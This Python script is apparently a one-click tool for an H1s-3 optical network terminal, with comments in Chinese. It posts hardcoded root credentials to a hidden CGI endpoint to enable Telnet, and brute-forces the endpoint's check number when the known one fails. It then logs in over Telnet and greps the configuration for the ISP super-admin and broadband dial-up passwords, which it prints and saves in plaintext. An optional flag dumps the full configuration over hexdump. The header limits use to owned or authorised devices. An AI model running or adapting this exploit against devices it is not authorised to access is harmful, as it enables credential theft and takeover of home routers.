#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
H1s-3 一键工具 v1.0.0 = 默认只读超密；只有明确要求时才导出配置
整合：确认码开 Telnet → 读超密 → 存日志。
v1.0.0 变更：默认不再导出配置；加 --export 参数才备份；BAT 改为看完输出后输入 B 备份、输入 Q 退出，误触按键不退出。
v3.3：内置便携 Python 运行时（runtime/），换电脑零安装；BAT 增加解释器自检与退出码检查。
仅用于本人/已授权设备。日志与导出文件含明文密码，注意保管。
"""
import socket, time, select, re, sys, os, datetime, argparse
import urllib.request, urllib.error

IP = "192.168.1.1"
TL_USER, TL_PW = "root", "123456"
CFG = "/config/worka/backup_lastgood.xml"
KNOWN_CHECKNUM = 0x336
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
TMP = "/tmp/cfg_export.tgz"
END = "ZENDZ9F3AZ"

# ---------- 基础 ----------
def port_open(port, timeout=1.5):
    s = socket.socket(); s.settimeout(timeout)
    try:
        s.connect((IP, port)); return True
    except Exception:
        return False
    finally:
        s.close()

def unique_export_path(directory, prefix, ext=".tar.gz"):
    """生成绝不覆盖的导出路径：毫秒时间戳；若同名已存在则追加 _2/_3..."""
    ms = datetime.datetime.now().strftime("%Y%m%d_%H%M%S_%f")[:-3]
    base = "%s_%s" % (prefix, ms)
    path = os.path.join(directory, base + ext)
    n = 2
    while os.path.exists(path):
        path = os.path.join(directory, "%s_%d%s" % (base, n, ext))
        n += 1
    return path, os.path.basename(path)

def save_log(lines):
    ts = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    path = os.path.join(BASE_DIR, "工具日志_%s.txt" % ts)
    try:
        with open(path, "w", encoding="utf-8") as f:
            f.write("\n".join(lines) + "\n")
        print("\n[日志] 已保存: %s" % os.path.basename(path), flush=True)
    except Exception as e:
        print("\n[日志] 写入失败: %s" % e, flush=True)

# ---------- 开 Telnet ----------
FIXED = ("mode_name=/boaform/set_telenet_enabled&nonedata=0.0&length=5"
         "&mode=save&user_name=root&user_password=123456&telenet_enabled=1")
URL = "http://%s/boaform/set_telenet_enabled.cgi" % IP
UA = {"User-Agent": "Mozilla/5.0", "Accept": "*/*",
      "Content-Type": "application/x-www-form-urlencoded",
      "Referer": "http://%s/webcmcc/telnet.html" % IP}

def post_checknum(n):
    hexval = format(n, "x")
    body = "%s&user_checknum=%s" % (FIXED, hexval)
    req = urllib.request.Request(URL, data=body.encode(), headers=UA, method="POST")
    for attempt in range(3):
        try:
            with urllib.request.urlopen(req, timeout=3) as r:
                return hexval, r.read().decode("utf-8", "replace").strip()
        except urllib.error.HTTPError as e:
            if e.code in (502, 503, 504):
                time.sleep(4); continue
            return hexval, "HTTP%d" % e.code
        except Exception as e:
            if attempt == 2:
                return hexval, "ERR:" + type(e).__name__
            time.sleep(2)
    return hexval, "ERR:retries"

def wait_reboot(p, max_wait=150):
    p("[·] 等待光猫重启恢复...")
    t0 = time.time()
    while time.time() - t0 < 20:
        if not port_open(80, 1): break
        time.sleep(2)
    while time.time() - t0 < max_wait:
        if port_open(80, 1):
            p("[·] 光猫已恢复"); time.sleep(2); return True
        time.sleep(3)
    return False

def ensure_telnet(p):
    if port_open(23):
        p("[√] Telnet(23) 已开")
        return True
    p("[·] Telnet(23) 未开，自动开启...")
    if not port_open(80):
        p("[!] 光猫 80 端口不通。请确认电脑连光猫网络、IP 为 192.168.1.x")
        return False
    hexval, resp = post_checknum(KNOWN_CHECKNUM)
    if "CHECKNUMERROR" not in resp:
        p("[√] 已知确认码 0x%s 生效" % hexval)
    else:
        p("[·] 已知确认码失效，遍历中...")
        found = False
        for n in range(0, 70000):
            hexval, resp = post_checknum(n)
            if n % 100 == 0: p("  试到 %d" % n)
            if "CHECKNUMERROR" not in resp:
                p("[√] 找到确认码 0x%s" % hexval); found = True; break
        if not found:
            p("[!] 未找到确认码"); return False
    wait_reboot(p)
    if port_open(23):
        p("[√] Telnet 已开启"); return True
    p("[!] 23 端口仍不开，拔光猫电源 10 秒插回再试")
    return False

# ---------- Telnet 通用 ----------
def drain(s, t):
    buf = b""; end = time.time() + t
    while time.time() < end:
        r, _, _ = select.select([s], [], [], 0.15)
        if r:
            try: c = s.recv(65536)
            except Exception: break
            if not c: break
            buf += c
    return buf

def telnet_connect():
    s = socket.socket(); s.settimeout(3)
    s.connect((IP, 23)); s.settimeout(0.5)
    drain(s, 0.8)
    s.sendall((TL_USER + "\r\n").encode()); drain(s, 0.6)
    s.sendall((TL_PW + "\r\n").encode());  drain(s, 1.0)
    return s

# ---------- 读超密 ----------
def read_superpw(s):
    s.sendall(('grep -iE "aucTeleAccountPassword|aucTeleAccountName|aucUsername|aucPassword" %s; echo ===END===\r\n' % CFG).encode())
    out = drain(s, 2).decode("utf-8", "replace")
    def grab(name):
        m = re.search(r'Name="%s"\s+Value="([^"]*)"' % name, out)
        return m.group(1) if m else None
    users = re.findall(r'Name="aucUsername"\s+Value="([^"]*)"', out)
    passes = re.findall(r'Name="aucPassword"\s+Value="([^"]*)"', out)
    bband = next(((u, pw) for u, pw in zip(users, passes)
                  if u.strip() and u != "hgu" and "@" not in u and len(u) >= 7), None)
    return {"name": grab("aucTeleAccountName") or "CMCCAdmin",
            "pw": grab("aucTeleAccountPassword"), "bband": bband}

# ---------- 导出配置 ----------
def export_config(s, p):
    p("[·] 打包光猫配置...")
    s.sendall(("cd / && tar -czf %s config 2>/dev/null && echo PACKOK\r\n" % TMP).encode())
    if "PACKOK" not in drain(s, 5).decode("utf-8", "replace"):
        p("[!] 配置打包失败"); return None
    cmd = "hexdump -C %s; echo; B=Z9F3A; echo ZEND${B}Z\r\n" % TMP
    s.sendall(cmd.encode())
    raw = b""; end_t = time.time() + 180; last = time.time()
    while time.time() < end_t:
        r, _, _ = select.select([s], [], [], 0.3)
        if r:
            try: c = s.recv(65536)
            except Exception: break
            if not c: break
            raw += c; last = time.time()
        elif time.time() - last > 4: break
        if END.encode() in raw: break
    text = raw.decode("utf-8", "replace").split(END)[0]
    hexbytes = re.findall(r"^[0-9a-fA-F]{8}\s+((?:[0-9a-fA-F]{2}\s+){1,16})", text, re.M)
    data = bytearray()
    for h in hexbytes:
        data.extend(bytes.fromhex(h))
    if len(data) < 1000 or bytes(data[:2]) != b"\x1f\x8b":
        p("[!] 配置数据校验失败（%d 字节）" % len(data)); return None
    p("[√] 配置打包读取成功（%d 字节）" % len(data))
    return bytes(data)

def main(argv=None):
    ap = argparse.ArgumentParser(description="冬阳 H1s-3 工具（默认只读超密，不导出配置）")
    ap.add_argument("--export", action="store_true", help="同时导出完整配置 tar.gz（默认不导出）")
    args = ap.parse_args(argv)
    lines = []
    def p(msg=""):
        print(msg, flush=True); lines.append(msg)

    p("=" * 60)
    p(" 冬阳 H1s-3 一键工具 v1.0.0（默认只读超密；--export 才备份配置）")
    p(" 仅用于本人/已授权设备 · 文件含明文密码，请勿外传")
    p("=" * 60)

    if not port_open(80):
        p("[!] 光猫 80 端口不通，请检查连接（IP 需 192.168.1.x）")
        save_log(lines); return 2
    if not ensure_telnet(p):
        save_log(lines); return 3

    try:
        s = telnet_connect()
    except Exception as e:
        p("[!] Telnet 连接失败: %s" % e)
        save_log(lines); return 4

    try:
        rp = read_superpw(s)
        p("")
        p("=" * 60)
        p("【当前 Web 超级管理员】")
        p("  账号 : %s" % rp["name"])
        p("  密码 : %s" % (rp["pw"] or "(未读到)"))
        if rp["bband"]:
            p("")
            p("【宽带拨号账号】")
            p("  账号 : %s" % rp["bband"][0])
            p("  密码 : %s" % rp["bband"][1])
        p("=" * 60)

        cfg = None
        if args.export:
            cfg = export_config(s, p)
    finally:
        try:
            s.sendall(("rm -f %s\r\nexit\r\n" % TMP).encode())
        except Exception:
            pass
        s.close()

    if cfg:
        path, name = unique_export_path(BASE_DIR, "H1s3光猫配置")
        with open(path, "wb") as f:
            f.write(cfg)
        p("[√] 配置已导出：%s（历史配置已保留）" % name)
    else:
        p("[i] 本次未导出配置。需要备份时，在窗口输入 B 回车，或命令行加 --export。")
    p("")
    p("动态密码会变；超密在此刻有效，用完不要外传。")
    save_log(lines)
    return 0

if __name__ == "__main__":
    sys.exit(main())
